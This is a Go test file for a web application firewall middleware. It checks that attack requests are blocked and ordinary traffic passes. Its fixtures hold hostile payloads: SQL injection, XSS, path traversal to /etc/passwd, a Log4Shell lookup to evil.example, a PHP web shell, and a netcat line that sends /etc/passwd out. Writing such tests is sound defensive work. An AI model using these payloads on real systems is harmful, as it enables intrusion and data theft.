package crs

import (
	"bytes"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"sync"
	"testing"
)

type recorder struct {
	mu     sync.Mutex
	events []Event
}

func (r *recorder) add(e Event) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.events = append(r.events, e)
}

// last waits for the server to finish the request, so call it after closing the server.
func (r *recorder) last(t *testing.T) Event {
	t.Helper()
	r.mu.Lock()
	defer r.mu.Unlock()
	if len(r.events) == 0 {
		t.Fatal("no event")
	}
	return r.events[len(r.events)-1]
}

var echo = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
	// Read everything first: net/http stops reading the request once the response has started.
	body, err := io.ReadAll(r.Body)
	if err != nil {
		panic(err)
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	w.Write(body)
})

// serve runs one request against a real server and returns the finished result.
func serve(t *testing.T, cfg Config, app http.Handler, req *http.Request) (*http.Response, string, *recorder) {
	t.Helper()
	rec := &recorder{}
	cfg.OnEvent = rec.add
	w, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer w.Close()
	srv := httptest.NewServer(w.Middleware(app))
	defer srv.Close()
	req.URL.Scheme, req.URL.Host, req.RequestURI = "http", srv.Listener.Addr().String(), ""
	req.Host = "app.example"
	if req.Header.Get("User-Agent") == "" {
		req.Header.Set("User-Agent", "Mozilla/5.0")
	}
	req.Header.Set("Accept", "*/*")
	resp, err := http.DefaultTransport.RoundTrip(req)
	if err != nil {
		t.Fatal(err)
	}
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	return resp, string(body), rec
}

func request(method, target, contentType, body string) *http.Request {
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	r := httptest.NewRequest(method, target, rd)
	if body == "" {
		r.Body = http.NoBody
	}
	if contentType != "" {
		r.Header.Set("Content-Type", contentType)
	}
	return r
}

const form = "application/x-www-form-urlencoded"

func TestBlocksKnownAttacks(t *testing.T) {
	t.Parallel()
	tests := map[string]struct {
		req *http.Request
		tag string
	}{
		"sql injection in query":         {request("GET", "/items?id=1%27%20OR%20%271%27=%271", "", ""), "attack-sqli"},
		"sql injection in form":          {request("POST", "/login", form, "user=-1839%27+or+%271%27%3D%271"), "attack-sqli"},
		"sql injection in json":          {request("POST", "/api", "application/json", `{"a":{"b":"1' OR '1'='1"}}`), "attack-sqli"},
		"sql injection in +json":         {request("POST", "/api", "application/vnd.api+json", `{"b":"1' OR '1'='1"}`), "attack-sqli"},
		"sql injection in PUT":           {request("PUT", "/api", "application/json", `{"b":"1' OR '1'='1"}`), "attack-sqli"},
		"sql injection in xml text":      {request("POST", "/soap", "text/xml", `<a><b>1' OR '1'='1</b></a>`), "attack-sqli"},
		"sql injection in xml attribute": {request("POST", "/soap", "text/xml", `<a b="1' OR '1'='1"/>`), "attack-sqli"},
		"cross-site scripting":           {request("GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "", ""), "attack-xss"},
		"path traversal":                 {request("GET", "/download?file=../../../../etc/passwd", "", ""), "attack-lfi"},
		"command injection":              {request("GET", "/ping?host=127.0.0.1;cat%20/etc/passwd", "", ""), "attack-rce"},
		"log4shell":                      {request("GET", "/?x=$%7Bjndi:ldap://evil.example/a%7D", "", ""), "language-java"},
		"php injection":                  {request("GET", "/?x=%3C?php%20system($_GET[1]);?%3E", "", ""), "attack-injection-php"},
		"hidden files are probed":        {request("GET", "/.env", "", ""), "attack-lfi"},
	}
	for name, tt := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			reached := false
			app := http.HandlerFunc(func(http.ResponseWriter, *http.Request) { reached = true })
			resp, body, rec := serve(t, Config{ExtraContentTypes: []string{"application/vnd.api+json"}}, app, tt.req)
			if resp.StatusCode != http.StatusForbidden || reached {
				t.Fatalf("status %d, reached the app: %v", resp.StatusCode, reached)
			}
			e := rec.last(t)
			if !e.Blocked || e.Status != 403 || e.InboundScore < 5 {
				t.Errorf("event = %+v", e)
			}
			if !slices.ContainsFunc(e.Matches, func(m Match) bool { return slices.Contains(m.Tags, tt.tag) }) {
				t.Errorf("no match tagged %s in %+v", tt.tag, e.Matches)
			}
			if !strings.Contains(body, e.ID) || e.ID == "" {
				t.Errorf("block page %q lacks the reference %q", body, e.ID)
			}
		})
	}
}

func TestPassesNormalTraffic(t *testing.T) {
	t.Parallel()
	var upload bytes.Buffer
	mw := multipart.NewWriter(&upload)
	mw.WriteField("title", "Semesterbilder från Åre")
	part, _ := mw.CreateFormFile("photo", "are.jpg")
	part.Write(bytes.Repeat([]byte{0xff, 0xd8, 0x00, 0x10}, 100_000)) // larger than the in-memory limit
	mw.Close()

	tests := map[string]*http.Request{
		"page":              request("GET", "/products/12?sort=price&page=2", "", ""),
		"swedish form":      request("POST", "/contact", form, "name=Åsa+Öberg&message=Hej!+Vad+kostar+frakten+till+Umeå%3F"),
		"json":              request("POST", "/api/orders", "application/json", `{"items":[{"id":1,"qty":2}],"note":"Ring på dörren"}`),
		"json without body": request("GET", "/api/orders", "application/json", ""),
		"soap":              request("POST", "/soap", "text/xml; charset=utf-8", `<?xml version="1.0"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><soap:Body><GetPrice xmlns="https://shop.example/prices"><Item xsi:type="string">Apples</Item></GetPrice></soap:Body></soap:Envelope>`),
		"put":               request("PUT", "/api/orders/1", "application/json", `{"qty":3}`),
		"delete":            request("DELETE", "/api/orders/1", "", ""),
		"upload":            request("POST", "/photos", mw.FormDataContentType(), upload.String()),
	}
	for name, req := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			want := ""
			if req.Body != http.NoBody {
				b, _ := io.ReadAll(req.Body)
				want = string(b)
				req.Body = io.NopCloser(strings.NewReader(want))
			}
			resp, body, rec := serve(t, Config{}, echo, req)
			if resp.StatusCode != 200 {
				t.Fatalf("status %d, events %+v", resp.StatusCode, rec.events)
			}
			if body != want {
				t.Errorf("the app got a changed body: %d bytes, want %d", len(body), len(want))
			}
		})
	}
}

func TestDetectModeReportsWithoutBlocking(t *testing.T) {
	t.Parallel()
	var seen []Match
	app := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { seen = Matches(r.Context()) })
	resp, _, rec := serve(t, Config{Mode: ModeDetect}, app, request("GET", "/items?id=1%27%20OR%20%271%27=%271", "", ""))
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	if e := rec.last(t); e.Blocked || !e.WouldBlock || e.InboundScore < 5 {
		t.Errorf("event = %+v", e)
	}
	if len(seen) == 0 {
		t.Error("the app's handler cannot see the matches")
	}
}

func TestOffMode(t *testing.T) {
	t.Parallel()
	resp, _, rec := serve(t, Config{Mode: ModeOff}, echo, request("GET", "/?q=%3Cscript%3Ealert(1)%3C/script%3E", "", ""))
	if resp.StatusCode != 200 || len(rec.events) != 0 {
		t.Errorf("status %d, events %+v", resp.StatusCode, rec.events)
	}
}

func TestEventsHoldNoValues(t *testing.T) {
	t.Parallel()
	_, _, rec := serve(t, Config{}, echo, request("POST", "/login", form, "password=hemligt%27+OR+%271%27%3D%271"))
	e := rec.last(t)
	if !slices.ContainsFunc(e.Matches, func(m Match) bool {
		return slices.Contains(m.Fields, "ARGS_POST:password") || slices.Contains(m.Fields, "ARGS:password")
	}) {
		t.Errorf("the field is not named: %+v", e.Matches)
	}
	for _, m := range e.Matches {
		if strings.Contains(m.Message+strings.Join(m.Fields, " "), "hemligt") {
			t.Errorf("value leaked: %+v", m)
		}
	}
}

func TestRequestBodyLimit(t *testing.T) {
	t.Parallel()
	big := "a=" + strings.Repeat("x", 5000)
	cfg := Config{RequestBodyLimit: 1000}

	resp, _, rec := serve(t, cfg, echo, request("POST", "/", form, big))
	if e := rec.last(t); resp.StatusCode != 413 || !e.Blocked || e.Status != 413 {
		t.Errorf("status %d, event %+v", resp.StatusCode, e)
	}

	// Without a Content-Length the size is unknown until the body has been read.
	chunked := request("POST", "/", form, big)
	chunked.ContentLength = -1
	if resp, _, _ := serve(t, cfg, echo, chunked); resp.StatusCode != 413 {
		t.Errorf("chunked: status %d", resp.StatusCode)
	}

	cfg.Mode = ModeDetect
	if resp, body, _ := serve(t, cfg, echo, request("POST", "/", form, big)); resp.StatusCode != 200 || body != big {
		t.Errorf("detect: status %d, %d bytes", resp.StatusCode, len(body))
	}
}

func TestMalformedJSONIsRefused(t *testing.T) {
	t.Parallel()
	resp, _, _ := serve(t, Config{}, echo, request("POST", "/", "application/json", `{"a":`))
	if resp.StatusCode != 400 {
		t.Errorf("status %d", resp.StatusCode)
	}
}

func TestExclusions(t *testing.T) {
	t.Parallel()
	const attack = "text=1%27+OR+%271%27%3D%271"
	// Find out which rules the text trips, then exclude exactly those.
	_, _, rec := serve(t, Config{}, echo, request("POST", "/editor/save", form, attack))
	var rules []int
	for _, m := range rec.last(t).Matches {
		rules = append(rules, m.RuleID)
	}
	byPath := Config{Exclusions: []Exclusion{{Path: "/editor", Rules: rules}}}
	byParam := Config{Exclusions: []Exclusion{{Path: "/editor", Rules: rules, Params: []string{"text"}}}}
	everywhere := Config{Exclusions: []Exclusion{{Rules: rules}}}
	freeText := Config{Exclusions: []Exclusion{{Path: "/editor", Params: []string{"text", "json.text"}}}}

	tests := []struct {
		name   string
		cfg    Config
		path   string
		body   string
		status int
	}{
		{"below path", byPath, "/editor/save", attack, 200},
		{"the path itself", byPath, "/editor", attack, 200},
		{"other path", byPath, "/login", attack, 403},
		{"longer name", byPath, "/editorial", attack, 403},
		{"dot segments", byPath, "/editor/../login", attack, 403},
		{"encoded dot segments", byPath, "/editor/%2e%2e/login", attack, 403},
		{"encoded slash", byPath, "/editor/..%2flogin", attack, 403},
		{"double encoded", byPath, "/editor/%252e%252e/login", attack, 403},
		{"backslash", byPath, "/editor/..%5clogin", attack, 403},
		{"parameter", byParam, "/editor/save", attack, 200},
		{"other parameter", byParam, "/editor/save", strings.Replace(attack, "text", "title", 1), 403},
		{"whole app", everywhere, "/login", attack, 200},
		{"all rules for a parameter", freeText, "/editor/save", attack, 200},
		{"all rules for a parameter, other parameter", freeText, "/editor/save", strings.Replace(attack, "text", "title", 1), 403},
		{"all rules for a parameter, name of a parameter", freeText, "/editor/save", "text=a&%3Cscript%3Ealert(1)%3C/script%3E=1", 403},
		{"all rules for a parameter, other path", freeText, "/login", attack, 403},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			resp, _, rec := serve(t, tt.cfg, echo, request("POST", tt.path, form, tt.body))
			if resp.StatusCode != tt.status {
				t.Errorf("status %d, want %d; events %+v", resp.StatusCode, tt.status, rec.events)
			}
		})
	}
}

func TestExcludedBodies(t *testing.T) {
	t.Parallel()
	const octet, attack = "application/octet-stream", "text=1%27+OR+%271%27%3D%271"
	cfg := Config{ExtraContentTypes: []string{octet}, RequestBodyLimit: 1000,
		Exclusions: []Exclusion{{Path: "/upload", Bodies: []string{"application/x-git", octet}}}}
	for _, tt := range []struct {
		name, method, path, contentType, body string
		status                                int
	}{
		{"excluded", "POST", "/upload/1", octet, attack, 200},
		{"with a parameter", "POST", "/upload", "Application/Octet-Stream; charset=utf-8", attack, 200},
		{"larger than the limit", "POST", "/upload", octet, strings.Repeat("x", 5000), 200},
		{"other path", "POST", "/login", octet, attack, 403},
		{"dot segments", "POST", "/upload/%2e%2e/login", octet, attack, 403},
		{"form", "POST", "/upload", form, attack, 403},
		{"longer type", "POST", "/upload", octet + "x", attack, 403},
		{"attack in the address", "POST", "/upload?" + attack, octet, "x", 403},
	} {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			resp, body, rec := serve(t, cfg, echo, request(tt.method, tt.path, tt.contentType, tt.body))
			if resp.StatusCode != tt.status || tt.status == 200 && !strings.Contains(body, tt.body) {
				t.Errorf("status %d, want %d; %d bytes back; events %+v", resp.StatusCode, tt.status, len(body), rec.events)
			}
		})
	}
	two := request("POST", "/upload", octet, attack)
	two.Header.Add("Content-Type", form)
	if resp, _, _ := serve(t, cfg, echo, two); resp.StatusCode != 403 {
		t.Errorf("two content types: status %d", resp.StatusCode)
	}
	for _, e := range []Exclusion{{Bodies: []string{"application/json"}}, {Bodies: []string{"*/*"}}, {Bodies: []string{octet}, Rules: []int{942100}}} {
		if _, err := New(Config{Exclusions: []Exclusion{e}}); err == nil {
			t.Errorf("%+v was accepted", e)
		}
	}
}

func TestResponseInspection(t *testing.T) {
	t.Parallel()
	leak := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		io.WriteString(w, "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version")
	})
	if resp, _, _ := serve(t, Config{}, leak, request("GET", "/", "", "")); resp.StatusCode != 200 {
		t.Errorf("off: status %d", resp.StatusCode)
	}
	resp, body, rec := serve(t, Config{InspectResponses: true}, leak, request("GET", "/", "", ""))
	if resp.StatusCode != 403 || strings.Contains(body, "MySQL") {
		t.Errorf("on: status %d, body %q", resp.StatusCode, body)
	}
	if !rec.last(t).Blocked {
		t.Error("the event is not marked as blocked")
	}
}

func TestStreamsResponses(t *testing.T) {
	t.Parallel()
	release := make(chan struct{})
	w, err := New(Config{})
	if err != nil {
		t.Fatal(err)
	}
	defer w.Close()
	srv := httptest.NewServer(w.Middleware(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		io.WriteString(w, "data: 1\n\n")
		http.NewResponseController(w).Flush()
		<-release
	})))
	defer srv.Close()
	defer close(release)
	resp, err := http.Get(srv.URL)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	buf := make([]byte, 9)
	if _, err := io.ReadFull(resp.Body, buf); err != nil || string(buf) != "data: 1\n\n" {
		t.Errorf("%q, %v", buf, err)
	}
}

func TestValidate(t *testing.T) {
	t.Parallel()
	bad := map[string]Config{
		"mode":           {Mode: "maybe"},
		"paranoia":       {ParanoiaLevel: 5},
		"threshold":      {InboundThreshold: -1},
		"memory limit":   {RequestBodyLimit: 10, RequestBodyInMemoryLimit: 20},
		"method":         {AllowedMethods: []string{"GET'"}},
		"content type":   {ExtraContentTypes: []string{`a/b| "`}},
		"path":           {Exclusions: []Exclusion{{Path: `/a" "`, Rules: []int{942100}}}},
		"dot path":       {Exclusions: []Exclusion{{Path: "/a/../b", Rules: []int{942100}}}},
		"no rules":       {Exclusions: []Exclusion{{Path: "/a"}}},
		"scoring rule":   {Exclusions: []Exclusion{{Rules: []int{949110}}}},
		"parameter name": {Exclusions: []Exclusion{{Rules: []int{942100}, Params: []string{"a,b"}}}},
	}
	for name, cfg := range bad {
		if _, err := New(cfg); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	if err := (Config{}).Validate(); err != nil {
		t.Errorf("zero config: %v", err)
	}
}

func TestFreeTextInJSON(t *testing.T) {
	t.Parallel()
	cfg := Config{Exclusions: []Exclusion{{Params: []string{"json.message"}}}}
	for _, text := range []string{
		"1' OR '1'='1", "<script>alert(1)</script>", "; cat /etc/passwd | nc 10.0.0.1 80", "../../etc/passwd",
		"SELECT * FROM users; DROP TABLE x --", "${jndi:ldap://x/a}", "<?php system($_GET[1]); ?>", "powershell -enc AAAA",
	} {
		for field, status := range map[string]int{"message": 200, "title": 403} {
			body, _ := json.Marshal(map[string]string{field: text})
			if resp, _, rec := serve(t, cfg, echo, request("POST", "/posts", "application/json", string(body))); resp.StatusCode != status {
				t.Errorf("%s=%s: %d, want %d: %+v", field, text, resp.StatusCode, status, rec.events)
			}
		}
	}
}

func BenchmarkJSONRequest(b *testing.B) {
	w, err := New(Config{})
	if err != nil {
		b.Fatal(err)
	}
	h := w.Middleware(echo)
	b.ReportAllocs()
	for b.Loop() {
		r := request("POST", "/api/orders?page=2", "application/json", `{"items":[{"id":1,"qty":2}],"note":"Ring"}`)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		h.ServeHTTP(httptest.NewRecorder(), r)
	}
}
